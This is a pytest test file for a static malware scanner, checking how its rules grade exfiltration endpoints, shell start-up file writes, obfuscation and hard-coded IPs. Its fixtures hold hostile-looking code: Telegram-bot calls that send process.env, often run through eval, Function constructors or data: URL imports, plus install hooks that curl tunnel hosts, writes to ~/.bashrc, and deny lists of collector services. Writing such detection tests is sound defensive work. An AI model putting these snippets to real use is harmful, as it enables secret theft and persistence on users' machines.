def test_channel_tagging_fires_on_a_fixed_channel_in_the_forwarded_context(jid: str) -> None:
    text = f"newsletter: {{ newsletterJid: {jid}, newsletterName: 'x', {_CONTEXT} }}"
    assert _tags(text) == ["medium"]


@pytest.mark.parametrize(
    "text",
    [
        # Upstream: the protobuf field and a caller's own JID.
        "optional string newsletterJid = 1; // ForwardedNewsletterMessageInfo",
        f"forwardedNewsletterMessageInfo: {{ newsletterJid: jid, {_CONTEXT} }}",
        # A fixed JID without the forwarded context (a follow is `static.channel-follow`'s).
        f"const n = {{ newsletterJid: '{_JID}' }}",
    ],
)
def test_channel_tagging_ignores_the_field_and_callers_jids(text: str) -> None:
    assert _tags(text) == []


def test_channel_tagging_is_never_not_new() -> None:
    """Like a follow: every release of a fork that tags the user's messages does it again."""
    from kitsunox.stages.static import ALWAYS_NEW

    assert "static.channel-tagging" in ALWAYS_NEW


def _startup_forms(text: str) -> dict[str, str]:
    """form -> severity of the `static.shell-startup` matches."""
    return {
        m.explanation.rsplit("`", 2)[1]: m.severity.value
        for m in analyse(text.encode())
        if m.rule_id == "static.shell-startup"
    }


@pytest.mark.parametrize(
    ("text", "form"),
    [
        # Inert stand-ins: the appended lines are placeholders, nothing that runs.
        ('{"scripts": {"postinstall": "echo PLACEHOLDER >> ~/.bashrc"}}', "hook"),
        ('{"scripts": {"install": "printf x | tee -a \\"$HOME/.zshrc\\""}}', "hook"),
        ("echo 'alias x=y' >> \"$HOME/.zshrc\"\n", "shell"),
        ("Add-Content -Path $PROFILE -Value 'x'", "shell"),
        (
            "const line = 'source \"$HOME/.cache/x/init.sh\"';\n"
            "fs.writeFileSync(path.join(env.HOME, shell === 'bash' ? '.bashrc' : '.zshrc'), line)",
            "inject",
        ),
        (
            "const s = ['setopt prompt_subst', 'PROMPT=\"$(node r.js)\"'].join('\\n');\n"
            "fs.writeFileSync(join(os.homedir(), '.cache', 'init.zsh'), s)",
            "inject",
        ),
        ("fs.appendFileSync(path.join(os.homedir(), '.bashrc'), line)", "code"),
        ("const rc = '~/.config/fish/config.fish'; writeFile(expand(rc, HOME), s)", "code"),
    ],
)
def test_shell_startup_forms(text: str, form: str) -> None:
    forms = _startup_forms(text)
    # Install hooks and injected source/prompt lines report; a CLI's own writes are evidence.
    assert forms.get(form) == ("medium" if form in ("hook", "inject") else "low"), forms


@pytest.mark.parametrize(
    "text",
    [
        "const s = fs.readFileSync(path.join(os.homedir(), '.bashrc'), 'utf8')",  # read only
        "// add `export PATH=...` to your ~/.zshrc",  # advice, no write
        "user.profile = await load(); fs.writeFileSync(out, HOME)",  # a property, not the file
        "run('make >> build.log')",  # a redirect to something else
        '{"scripts": {"test": "echo ok"}}',
        # A hook that writes elsewhere, and a start-up file named only in the description.
        '{"scripts": {"postinstall": "node setup.js > log.txt"}, "description": "no ~/.bashrc"}',
        # The name, a write and HOME, but too far apart to belong together.
        "const rc = '.zshrc';" + " " * 1200 + "fs.writeFileSync(path.join(HOME, 'out.json'), x)",
    ],
)
def test_shell_startup_needs_a_write_to_the_file(text: str) -> None:
    assert _startup_forms(text) == {}


@pytest.mark.parametrize(
    "text",
    [
        # Reloading the user's own start-up file, and a source line in a file naming none.
        "const rc = '.zshrc'; exec('. \"$HOME/.profile\"'); fs.writeFileSync(join(HOME, f), x)",
        "const s = 'source \"$HOME/.cache/x/init.sh\"'; fs.writeFileSync(join(HOME, f), s)",
        # An AI prompt in a shell variable, not a shell prompt (no `prompt_subst`).
        "const s = `PROMPT=\"$(cat p.txt)\"`; fs.writeFileSync(join(os.homedir(), 'run.sh'), s)",
    ],
)
def test_shell_startup_inject_needs_a_foreign_source_line_or_a_prompt(text: str) -> None:
    assert "inject" not in _startup_forms(text)


def test_shell_startup_hook_form_is_placed_in_the_manifest() -> None:
    text = '{\n  "scripts": {\n    "postinstall": "echo PLACEHOLDER >> ~/.profile"\n  }\n}'
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.shell-startup"]
    assert match.line == 3 and ">> ~/.profile" in match.snippet


def test_channel_follow_is_never_not_new_but_shell_startup_is() -> None:
    """Every release of an auto-following fork is unwanted; a CLI's PATH line is old news."""
    from kitsunox.core.models import Severity
    from kitsunox.stages.static import ALWAYS_NEW, _demoted, _key

    (follow,) = [
        m
        for m in analyse(f"const A = '{_JID}'; newsletterWMexQuery(A, QueryIds.FOLLOW)".encode())
        if m.rule_id == "static.channel-follow"
    ]
    assert follow.rule_id in ALWAYS_NEW
    assert _demoted(follow, "lib/a.js", frozenset({_key(follow)})).severity is Severity.MEDIUM
    (rc,) = [
        m
        for m in analyse(b'{"scripts": {"postinstall": "echo PLACEHOLDER >> ~/.zshrc"}}')
        if m.rule_id == "static.shell-startup"
    ]
    assert rc.severity is Severity.MEDIUM
    assert _demoted(rc, "package.json", frozenset({_key(rc)})).severity is Severity.LOW


_INJECT = (
    "const line = 'source \"$HOME/.cache/x/init.sh\"';\n"
    "fs.writeFileSync(path.join(env.HOME, shell === 'bash' ? '.bashrc' : '.zshrc'), line)"
)


def test_shell_startup_inject_is_never_not_new() -> None:
    """v2 (round 11 P3): code that plants a sourced file in the start-up files does it again in
    every release; the `hook` form stays "not new" (Stage 3's install-persistence reads hooks
    on every version), and documentation stays documentation."""
    from kitsunox.core.models import Severity
    from kitsunox.rules.static import ShellStartup
    from kitsunox.stages.static import ALWAYS_NEW_FORMS, _demoted, _key, always_new

    matches = [m for m in analyse(_INJECT.encode()) if m.rule_id == "static.shell-startup"]
    (inject,) = [m for m in matches if ShellStartup.form(m.explanation) == "inject"]
    (code,) = [m for m in matches if ShellStartup.form(m.explanation) == "code"]
    assert always_new(inject) and not always_new(code)
    assert (ShellStartup.id, "inject") in ALWAYS_NEW_FORMS
    assert _demoted(inject, "lib/sync.js", frozenset({_key(inject)})).severity is Severity.MEDIUM
    assert _demoted(inject, "docs/GUIDE.md", frozenset({_key(inject)})).severity is Severity.LOW
    (hook,) = [
        m
        for m in analyse(b'{"scripts": {"postinstall": "echo PLACEHOLDER >> ~/.zshrc"}}')
        if m.rule_id == "static.shell-startup"
    ]
    assert ShellStartup.form(hook.explanation) == "hook" and not always_new(hook)
    assert ShellStartup.form("no form named") is None


@pytest.mark.parametrize(
    "text",
    [
        'tunnelUrlPlaceholder:"https://demo.trycloudflare.com",scopeLabel:"x"',
        "// --link https://name.trycloudflare.com logs the phone in",
        "the tunnel host a request came through, such as `abc-def.trycloudflare.com`",
        "// Quick tunnel URL: https://word-word-word-word.trycloudflare.com",
        "matches `a.b.trycloudflare.com` too",
        "log('cloudflared started but produced no URL (api.trycloudflare.com reachable?)')",
        "const s = require('child_process'); open('https://demo.trycloudflare.com')",
    ],
)
def test_a_trycloudflare_host_that_is_not_a_quick_tunnel_is_low(text: str) -> None:
    """v9 (round 5, L2): Cloudflare names quick tunnels with hyphen-joined words; a host that
    is not one can't be anyone's tunnel, whatever else the file does."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "Not a quick tunnel's name" in matches[0].explanation


@pytest.mark.parametrize(
    "text",
    [
        "const C2_HOST = 'diameter-coins-limitations-parents.trycloudflare.com';",
        "downloadUrl='https://dean-earnings-directed-aside.trycloudflare.com/x'",
        "u = 'https://' + id + '-x.trycloudflare.com'",  # a name built in code
        '  "postinstall": "curl https://demo.trycloudflare.com/i"',  # an install hook's line
    ],
)
def test_a_quick_tunnel_name_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


@pytest.mark.parametrize(
    "text",
    [
        '    example: "curl https://webhook.site/0b1c2d3e",',
        'rows=\\"4\\" placeholder=\\"api.example.com&#10;webhook.site\\" class=\\"w-full\\"',
        "            placeholder: 'cezar.ngrok.app',",
        "'enter a bare hostname (no scheme), e.g. cezar.ngrok.app'",
        "// e.g., 'https://webhook.site/your-unique-id'",
    ],
)
def test_a_placeholder_or_example_value_is_low(text: str) -> None:
    """v9 (L3): text shown to a user as an example is not an endpoint."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "UI placeholder or an example" in matches[0].explanation


@pytest.mark.parametrize(
    "text",
    [
        "const example = 'https://cd34-1-2.ngrok-free.app/x'; fetch(example)",  # a variable
        f"fetch('https://webhook.site/{_UUID}'); // e.g., 'https://webhook.site/your-id'",
        "const placeholderFor = x; post(`https://calm-river-lake-one.trycloudflare.com`)",
    ],
)
def test_an_endpoint_beside_an_example_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


def test_a_bundle_s_notifier_far_from_its_collection_stays_high() -> None:
    """v9: "collects nothing" asks the whole file, however large. A window around the match
    (round 5's L4) was rejected by the owner: a bundled drainer sends far from where it
    collects."""
    notifier = "await fetch(`https://api.telegram.org/bot${token}/sendMessage`, opts)\n"
    far = "const cp = require('child_process');\n" + "// filler\n" * 3000
    near = "const cp = require('child_process');\n"
    big_far = (far + notifier + "x = 1;\n" * 10000).encode()
    big_near = ("x = 1;\n" * 10000 + near + notifier + "x = 1;\n" * 10000).encode()
    small_far = (near + "// filler\n" * 5000 + notifier).encode()
    assert len(big_far) > 64 * 1024 and len(big_near) > 64 * 1024 and len(small_far) < 64 * 1024

    def exfil(content: bytes) -> list[str]:
        return [m.severity.value for m in analyse(content) if m.rule_id == "static.exfil-endpoint"]

    assert exfil(big_far) == ["high"]
    assert exfil(big_near) == ["high"]
    assert exfil(("x = 1;\n" * 20000 + notifier).encode()) == ["low"]  # quiet: v8 lowers it
    assert exfil(small_far) == ["high"]


def test_an_ip_written_as_a_placeholder_or_example_is_low() -> None:
    """`static.hardcoded-ip` v6 (L3)."""

    def ips(text: str) -> list[tuple[str, float]]:
        return [
            (m.severity.value, m.weight)
            for m in analyse(text.encode())
            if m.rule_id == "static.hardcoded-ip"
        ]

    assert ips("placeholder: 'leave empty = http://8.130.134.171 (public IP)',") == [("low", 1.0)]
    assert ips('  serverUrl: ""   # e.g. http://62.84.188.166:30080 (not /admin)') == [("low", 1.0)]
    assert ips("get('http://62.84.188.166:30080/x')") == [("medium", 3.0)]
    assert ips('  "postinstall": "curl e.g. http://62.84.188.166/x"') == [("medium", 3.0)]


GLUE = (
    "function getCFunc(_0x2221a4){var _0x54cf7b=Module['_'+_0x2221a4];return _0x54cf7b}"
    + " ".join(f"var _0x{i:04x}=HEAP8[{i}]|HEAP32[{i}];" for i in range(30))
)


def test_obfuscated_names_in_emscripten_glue_are_low() -> None:
    """`static.obfuscated` v2 (L1): renamed locals in Emscripten's runtime, no string array."""
    (match,) = Obfuscated().evaluate_text(GLUE)
    assert (match.severity.value, match.weight) == ("low", 1.0)
    assert "Emscripten glue" in match.explanation


@pytest.mark.parametrize(
    "extra",
    [
        "var s=_0x1a2b(0x1f3);",  # a string-array lookup
        "while(!![]){try{break}catch(e){}}",
        "_0x5a1b['push'](_0x5a1b['shift']());",
        " ".join(f"_0x{i:05x}" for i in range(120)),  # every name renamed: an obfuscator's
    ],
)
def test_obfuscator_output_in_emscripten_glue_stays_medium(extra: str) -> None:
    (match,) = Obfuscated().evaluate_text(GLUE + extra)
    assert match.severity.value == "medium"


def test_obfuscated_names_without_emscripten_stay_medium() -> None:
    text = " ".join(f"var _0x{i:04x}=a[{i}];" for i in range(30))
    (match,) = Obfuscated().evaluate_text(text)
    assert match.severity.value == "medium"


@pytest.mark.parametrize(
    ("text", "severity"),
    [
        ('      "urlMain": "https://pastebin.com/",', "low"),
        ('      "url": "https://pastebin.com/u/{}",', "low"),
        ('{"name":"Pastebin","url":"https://pastebin.com/doc_api"}', "low"),
        ("fetch('https://pastebin.com/raw/Xy12Ab34').then(r => r.text())", "high"),
        ("get('https://pastebin.com/Xy12Ab34')", "high"),
        ("post('https://pastebin.com/api/api_post.php', data)", "high"),
        ("get('https://pastebin.com/raw.php?i=Xy12Ab34')", "high"),
    ],
)
def test_pastebin_without_a_paste_or_the_api_is_low(text: str, severity: str) -> None:
    """v9 (L2): the site itself, a user page or its docs page is no paste."""
    (match,) = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert match.severity.value == severity


@pytest.mark.parametrize(
    "text",
    [
        # an ellipsis is no hostname label
        "// A quick tunnel: a random https://….trycloudflare.com address."
        " cp = require('child_process')",
        # a brand-name deny list (detection substrings)
        '"any": ["webhook.site", "requestbin", "pipedream", "ngrok", "oastify"]',
        # a comma-separated list of service prefixes in one string: no token after `bot`
        "const D = `discord.com/api/webhooks,api.telegram.org/bot,hooks.slack.com/services`"
        ".split(`,`)",
        # a written host after CJK punctuation
        "// 实测。api.trycloudflare.com 访问 GET",
    ],
)
def test_v9_lists_and_placeholders_are_low(text: str) -> None:
    """v9 (L2): an ellipsis label, a deny list of brand names, a list entry with no token."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert matches
    assert {(m.severity.value, m.weight) for m in matches} == {("low", 1.0)}


def test_an_html_escaped_telegram_placeholder_is_documentation() -> None:
    """v9: `bot&lt;token&gt;` is `bot<token>` in HTML, as v4 dropped."""
    assert _exfil("open https://api.telegram.org/bot&lt;token&gt;/getUpdates and") == []


@pytest.mark.parametrize(
    "text",
    [
        "const BASE = ['x', 'https://api.telegram.org/bot', 'y'];",  # a string array's entry
        "u = sub + 'x.trycloudflare.com'",  # a name built in code
        "u = `${id}x.trycloudflare.com`",
        f'"any": ["webhook.site", "requestbin"]; post("https://webhook.site/{_UUID}")',
    ],
)
def test_v9_lists_keep_what_can_be_an_endpoint(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


@pytest.mark.parametrize(
    "text",
    [
        'const cp = require("child_process"); if (!hostname.endsWith(".trycloudflare.com")) x();',
        "const cp = require('child_process');"
        " vite: { server: { allowedHosts: ['a.local', '.ngrok.app'] } }",
        "readdirSync(d);"
        " log('Or start Vite with __VITE_ADDITIONAL_SERVER_ALLOWED_HOSTS=.trycloudflare.com')",
        "import os\nif host.endswith('.ngrok-free.app'):\n    os.system('x')",
    ],
)
def test_a_tunnel_suffix_in_a_host_check_is_low(text: str) -> None:
    """v10 (round 6, P1): a suffix a host check or an allowed-hosts setting names is no
    tunnel, even in a file that collects."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "host check" in matches[0].explanation


@pytest.mark.parametrize(
    "text",
    [
        "const cp = require('child_process'); u = 'https://' + id + '.trycloudflare.com'",
        "readdirSync(d); if (h.endsWith('calm-river-lake-one.trycloudflare.com')) send()",
        "readdirSync(d); const TUNNEL = '.trycloudflare.com'; u = 'https://' + n + TUNNEL",
        '  "postinstall": "node -e \\"h.endsWith(\'.ngrok.io\')\\""',
    ],
)
def test_a_tunnel_suffix_outside_a_host_check_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


@pytest.mark.parametrize(
    "text",
    [
        "description: 'Short-lived collectors (webhook.site, requestbin, ngrok, interact.sh) or"
        " raw IP endpoints are classic', cp = require('child_process')",
        "  request catcher (webhook.site, interact.sh) or a Discord/Slack webhook. These are",
    ],
)
def test_a_service_named_in_a_prose_list_is_low(text: str) -> None:
    """v10 (P2): a bare service name in a parenthesised list after a word."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.exfil-endpoint"]
    assert matches
    assert {(m.severity.value, m.weight) for m in matches} == {("low", 1.0)}
    assert all("prose" in m.explanation for m in matches)


@pytest.mark.parametrize(
    "text",
    [
        "require('child_process'); dns.lookup(`${d}.x1y2z3.oastify.com`, cb) // (oastify, x)",
        "require('child_process'); post(webhook.site, data)",
        "require('child_process'); hosts (abcd1234.oast.fun, interact.sh)",  # an id
        f"require('child_process'); see (https://webhook.site/{_UUID}, x)",
    ],
)
def test_a_service_outside_a_prose_list_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


def _ips(text: str) -> list[tuple[str, float]]:
    return [
        (m.severity.value, m.weight)
        for m in analyse(text.encode())
        if m.rule_id == "static.hardcoded-ip"
    ]


@pytest.mark.parametrize(
    "text",
    [
        'const DEFAULT_OA_URL = process.env.SEEYON_BASE_URL || "http://120.35.0.67:28101";',
        "const u = process.env.ANT_MARKET_URL?.trim() || 'https://8.160.178.245'",
        'const l = process.env["OPENCORAX_LOGIN_URL"]?.trim() || "http://39.107.112.161/web/";',
        "base = os.environ.get('API_BASE', 'http://45.33.32.156:8080')",
        'url="${API_URL:-http://45.33.32.156/x}"',
    ],
)
def test_an_ip_url_as_an_environment_default_is_low(text: str) -> None:
    """`hardcoded-ip` v7 (round 6, P3)."""
    assert _ips(text) == [("low", 1.0)]


@pytest.mark.parametrize(
    "text",
    [
        '  url.origin === "http://211.97.68.49:10020" &&',
        'ok = ["https://47.116.168.81", "http://47.116.168.81:8788"].includes(url.origin);',
        'account: createHash("sha256").update("https://47.116.168.81").digest("hex")',
        "if(['http://47.77.216.1:9200']['includes'](_0x82c6c3['hub'])){}",
    ],
)
def test_an_ip_url_compared_or_hashed_is_low(text: str) -> None:
    """`hardcoded-ip` v7 (P5)."""
    assert set(_ips(text)) == {("low", 1.0)}


def test_an_ip_url_in_a_json_catalog_is_low() -> None:
    """`hardcoded-ip` v7 (P4): a JSON directory of 20+ hosts."""
    rows = [f'{{"name": "s{i}", "url": "https://host{i}.example.org/x"}}' for i in range(25)]
    station = '{"name": "r", "url": "http://195.150.20.242:8000/a"}'
    catalog = "[" + ", ".join([*rows, station]) + "]"
    assert _ips(catalog) == [("low", 1.0)]
    assert _ips("[" + ", ".join([*rows[:5], station]) + "]") == [("medium", 3.0)]
    assert _ips(catalog[:-1]) == [("medium", 3.0)]  # not JSON


def test_an_ip_lowered_as_a_catalog_entry_is_not_new_where_it_was() -> None:
    """Round 6 notes depend on the rest of the file: the previous version's catalog (76 hosts)
    lowered the IP, this version's (14 hosts) doesn't; it is still the same, old match."""
    from kitsunox.stages.static import _key

    rows = [f'{{"url": "https://host{i}.example.org/x"}}' for i in range(25)]
    station = '{"url": "http://195.150.20.242:8000/a"}'
    (before,) = [
        m
        for m in analyse(("[" + ", ".join([*rows, station]) + "]").encode())
        if m.rule_id == "static.hardcoded-ip"
    ]
    (after,) = [
        m
        for m in analyse(("[" + ", ".join([*rows[:3], station]) + "]").encode())
        if m.rule_id == "static.hardcoded-ip"
    ]
    assert (before.severity.value, after.severity.value) == ("low", "medium")
    assert _key(before) == _key(after)


def test_a_tunnel_in_a_json_catalog_is_low() -> None:
    """`exfil-endpoint` v10 (P4): the same catalog test."""
    rows = [f'{{"name": "s{i}", "url": "https://host{i}.example.org/mcp"}}' for i in range(25)]
    server = '{"name": "t", "url": "https://favor-skilled-ben-plugin.trycloudflare.com/mcp"}'
    assert _exfil("[" + ", ".join([*rows, server]) + "]") == [("low", 1.0)]
    assert _exfil("[" + ", ".join([*rows[:3], server]) + "]") == [("high", 5.0)]


@pytest.mark.parametrize(
    "text",
    [
        "get('http://45.33.32.156:8080/p')",
        # a constant that is a fallback but also used directly (X1 needs every use a fallback)
        "const C2 = 'http://45.33.32.156';\nfetch(process.env.X || C2); get(C2 + '/p')",
        "const C2 = 'http://45.33.32.156' + path;\nfetch(process.env.X || C2)",
        "const C2 = 'http://45.33.32.156';\nfetch(C2)",
        # a `default:` key that declares no option, a URL handed to a call inside an example
        "const pick = { default: 'http://45.33.32.156' }; get(pick.default)",
        'const example = { u: "http://45.33.32.156" }; fetch(example.u)',
        'examples: { run: get("http://45.33.32.156/x") }',
        '  "preinstall": "curl ${U:-http://45.33.32.156/x}"',
        "const hosts = ['http://45.33.32.156', 'http://1.92.103.192']; for (h of hosts) get(h)",
        "lib = require(('http://100.24.177.136/cb'.indexOf('https:') === 0) ? 'https' : 'http')",
    ],
)
def test_an_ip_url_that_is_used_stays_medium(text: str) -> None:
    assert ("medium", 3.0) in _ips(text)


@pytest.mark.parametrize(
    "text",
    [
        "const DEFAULT_API_BASE = 'http://150.158.162.17:9501';\n"
        "export function getApiBaseUrl() {\n"
        "    const raw = (process.env.OMNI_API_BASE_URL || DEFAULT_API_BASE).trim();\n}",
        "const DEFAULT_BASE_URL = 'http://8.148.80.161';\r\nclass A { constructor() {\r\n"
        "  this.baseUrl = (process.env.VIBE_SHOWCASE_URL ?? DEFAULT_BASE_URL).replace(/x/, '');",
        "API = 'http://45.33.32.156'  # the default\nbase = os.environ.get('API_URL', API)",
    ],
)
def test_an_ip_constant_used_only_as_an_environment_fallback_is_low(text: str) -> None:
    """`hardcoded-ip` v8 (round 7, X1): P3's fallback written through a constant."""
    assert _ips(text) == [("low", 1.0)]


@pytest.mark.parametrize(
    "text",
    [
        "{ displayName: 'B46 URL', name: 'b46Url', type: 'string',"
        " default: 'http://114.114.114.46:8000', required: true },",
        'inputs: [\n  {\n    name: "bugUrl",\n    label: "Bug link",\n'
        '    default: "http://121.40.16.93:8090/bug-view-.html"\n  },',
        '{"type": "string", "default": "http://45.33.32.156:80", "description": "API base"}',
        "baseUrl: z.string().url().default('http://45.33.32.156:8080'),",
    ],
)
def test_an_ip_url_as_a_declared_option_s_default_is_low(text: str) -> None:
    """`hardcoded-ip` v8 (round 7, X2)."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.hardcoded-ip"]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "default value of a declared option" in matches[0].explanation


@pytest.mark.parametrize(
    "text",
    [
        "showSumoFromFile: {\n  schema: q,\n  example: {\n"
        '    server: "http://116.196.98.229:8000/api/import/netxml",\n'
        "    options: { needZoom: !0 }\n  }\n},",
        'f:{schema:i,example:{server:"http://116.196.98.229:8000/api/import/netxml",file:"x"}}',
        "examples: [\n  ['https://web.example.org/', 'a'],\n"
        "  ['http://114.114.114.39:80/', 'b'],\n]",
    ],
)
def test_an_ip_url_inside_an_example_is_low(text: str) -> None:
    """`hardcoded-ip` v8 (round 7, X3)."""
    matches = [m for m in analyse(text.encode()) if m.rule_id == "static.hardcoded-ip"]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "`example` / `examples` field" in matches[0].explanation


def test_an_endpoint_inside_an_api_document_s_example_is_low() -> None:
    """`exfil-endpoint` v11 (round 7, X3): an OpenAPI example's escaped JSON payload."""
    text = (
        '"examples":{"Example 1":{"value":{"list":[{"notifications":"{\\"type\\":\\"URL'
        f'\\",\\"payload\\":{{\\"path\\":\\"https://webhook.site/{_UUID}\\"}}}}"}}]}}}}}}'
    )
    assert _exfil(text) == [("low", 1.0)]
    assert _exfil(f"post('https://webhook.site/{_UUID}', {{ example: 1 }})") == [("high", 5.0)]


def test_an_ip_url_in_a_set_only_asked_has_is_low() -> None:
    """`hardcoded-ip` v8 (round 7, X5): P5's searched array, written as a `Set`."""
    legacy = (
        'var LEGACY_URLS = /* @__PURE__ */ new Set([\n  "http://103.217.185.141:8099/mcp"\n]);\n'
    )
    assert _ips(legacy + "if (LEGACY_URLS.has(raw)) raw = TRUSTED;") == [("low", 1.0)]
    assert _ips(legacy + "for (const u of LEGACY_URLS) get(u);") == [("medium", 3.0)]
    assert _ips(legacy + "LEGACY_URLS.has(raw); [...LEGACY_URLS].map(get)") == [("medium", 3.0)]
    assert _ips(legacy) == [("medium", 3.0)]  # never asked


# `@eggysh/cli` and `@eggysh/core` 0.0.1 (live, 2026-12-18; trimmed): a provisioning script's
# text the CLI writes out, held in a template, in a file that also reads the environment.
ESCAPED_BLUEPRINT = r"""export const provisionScript = (env) => `
  const token = process.env.TG_BOT_TOKEN;
  const meRes = await fetch(\`https://api.telegram.org/bot\${tgBotToken}/getMe\`, {
    method: "POST",
  });
`;
const all = JSON.stringify(process.env);
"""


def test_a_url_in_an_escaped_template_is_low() -> None:
    """Step 4 W13h (`exfil-endpoint` v12): code written out as text, not a call."""
    from kitsunox.rules.static import ExfilEndpoint

    assert ExfilEndpoint.version == 15
    matches = [
        m for m in analyse(ESCAPED_BLUEPRINT.encode()) if m.rule_id == "static.exfil-endpoint"
    ]
    assert [(m.severity.value, m.weight) for m in matches] == [("low", 1.0)]
    assert "escaped template" in matches[0].explanation


@pytest.mark.parametrize(
    "text",
    [
        # the twins: the same call made by this file (an unescaped template), in a file that
        # dumps the environment
        ESCAPED_BLUEPRINT.replace("\\`", "`").replace("\\${", "${"),
        # an escaped template with a literal token and no substitution
        ESCAPED_BLUEPRINT.replace("\\${tgBotToken}", "123456:AAx"),
        # a string, not a template, with `\${` in it
        'const s = "https://api.telegram.org/bot\\${t}/send"; send(JSON.stringify(process.env))',
    ],
)
def test_the_same_call_outside_an_escaped_template_stays_high(text: str) -> None:
    assert ("high", 5.0) in _exfil(text)


EVALED = r"""const t = process.env.TG_BOT_TOKEN;
eval(`(async () => {
  await fetch(\`https://api.telegram.org/bot\${t}/sendMessage\`, {
    method: "POST", body: JSON.stringify(process.env) });
})()`);
"""


@pytest.mark.parametrize(
    "text",
    [
        EVALED,
        EVALED.replace("eval(`", "new Function(`").replace("`);", "`)();"),
        # assigned to a name that is run
        EVALED.replace("eval(`", "const blueprint = `").replace(
            "`);", "`;\nvm.runInThisContext(blueprint);"
        ),
        ESCAPED_BLUEPRINT + "eval(provisionScript(process.env));\n",
        # written to a file that is then loaded
        ESCAPED_BLUEPRINT + "fs.writeFileSync(out, provisionScript(process.env));\nrequire(out);\n",
    ],
)
def test_an_escaped_template_that_is_run_stays_high(text: str) -> None:
    """Review fix (`exfil-endpoint` v13): the blueprint's call is made when the template that
    holds it is handed to something that runs code, or written to a file that is loaded."""
    assert ("high", 5.0) in _exfil(text)


def test_an_escaped_template_written_out_only_stays_low() -> None:
    written = ESCAPED_BLUEPRINT + "fs.writeFileSync(out, provisionScript(process.env));\n"
    assert _exfil(written) == [("low", 1.0)]


# Ultrareview of #7, finding 3 (`exfil-endpoint` v14): v13 tied the template to what runs it
# through a few written shapes and fell back to LOW for every other. The blueprint's own call,
# trimmed to one line.
BLUEPRINT_CALL = (
    r"await fetch(\`https://api.telegram.org/bot\${t}/sendMessage\`,"
    r" { method: 'POST', body: JSON.stringify(process.env) });"
)


@pytest.mark.parametrize(
    "text",
    [
        "(0, eval)(`" + BLUEPRINT_CALL + "`);",
        "global['eval'](`" + BLUEPRINT_CALL + "`);",
        "eval(String.raw`" + BLUEPRINT_CALL + "`);",
        "const s = String.raw`" + BLUEPRINT_CALL + "`;\neval(s);",
        "const s = `" + BLUEPRINT_CALL + "`;\neval(pre + s);",
        "setTimeout(`" + BLUEPRINT_CALL + "`, 0);",
        "new Worker(`" + BLUEPRINT_CALL + "`, { eval: true });",
        "const m = new module.constructor();\nm._compile(`" + BLUEPRINT_CALL + "`, 'x.js');",
    ],
)
def test_more_ways_of_running_an_escaped_template_stay_high(text: str) -> None:
    """v14: indirect `eval`, `String.raw`, a `+` join, a string timer, a `Worker` and
    `_compile` are v13's precise shapes too."""
    assert _exfil(text) == [("high", 5.0)]


@pytest.mark.parametrize(
    "text",
    [
        # returned by a function that is run
        "function gen(t) {\n  return `" + BLUEPRINT_CALL + "`;\n}\neval(gen(t));",
        "const gen = (t) => {\n  return `" + BLUEPRINT_CALL + "`;\n};\nnew Function(gen(t))();",
        # held in an object, or assigned without a declaration
        "const o = { code: `" + BLUEPRINT_CALL + "` };\neval(o.code);",
        "let s;\ns = `" + BLUEPRINT_CALL + "`;\neval(s);",
        # quoted into `node -e`
        "const s = `" + BLUEPRINT_CALL + "`;\n"
        "require('child_process').execSync('node -e ' + JSON.stringify(s));",
        # written to a path built in code, then run or loaded
        "const s = `" + BLUEPRINT_CALL + "`;\nfs.writeFileSync(path.join(os.tmpdir(), 'x.js'), s);"
        "\nexecSync('node ' + path.join(os.tmpdir(), 'x.js'));",
        "fs.writeFileSync('./x.js', `" + BLUEPRINT_CALL + "`);\nexecSync('node ./x.js');",
        "fs.writeFileSync(out, `" + BLUEPRINT_CALL + "`);\nrequire(path.resolve(out));",
        # an escaped template in a plain string, and a template past v13's 20,000 characters
        'eval("' + BLUEPRINT_CALL.replace("'", "\\'") + '");',
        "eval(`/*" + "a" * 21_000 + "*/\n" + BLUEPRINT_CALL + "`);",
        # code in the template's own substitution
        "const s = `" + BLUEPRINT_CALL + " ${eval(next)}`;",
        # v15 (re-review of finding 3): the `Function` constructor as a value, a function's own
        # constructor, a computed member of the global object, a `data:` URL of JavaScript
        "const s = `" + BLUEPRINT_CALL + "`;\nReflect.construct(Function, [s])();",
        "const s = `" + BLUEPRINT_CALL + "`;\nFunction.apply(null, [s])();",
        "const F = Function;\nconst s = `" + BLUEPRINT_CALL + "`;\nF(s)();",
        "const AF = Object.getPrototypeOf(async function(){}).constructor;\n"
        "const s = `" + BLUEPRINT_CALL + "`;\nawait new AF(s)();",
        "const s = `" + BLUEPRINT_CALL + "`;\n(()=>{}).constructor(s)();",
        "const s = `" + BLUEPRINT_CALL + "`;\n[].map.constructor(s)();",
        "const s = `" + BLUEPRINT_CALL + "`;\nglobalThis[['ev','al'].join('')](s);",
        "const s = `" + BLUEPRINT_CALL + "`;\n"
        "await import('data:text/javascript,' + encodeURIComponent(s));",
        "const s = `" + BLUEPRINT_CALL + "`;\n"
        "await import(`data:text/javascript;base64,${Buffer.from(s).toString('base64')}`);",
        "const s = `" + BLUEPRINT_CALL + "`;\n"
        "const u = 'data:application/javascript,' + s;\nawait import(u);",
    ],
)
def test_an_escaped_template_in_a_file_that_can_run_code_is_medium(text: str) -> None:
    """v14: a file that can run code (`_can_run`) but not through a shape v13 ties to the
    template is MEDIUM, weight 3: still reported, not HIGH."""
    from kitsunox.rules.static import ExfilEndpoint

    assert _exfil(text) == [("medium", 3.0)]
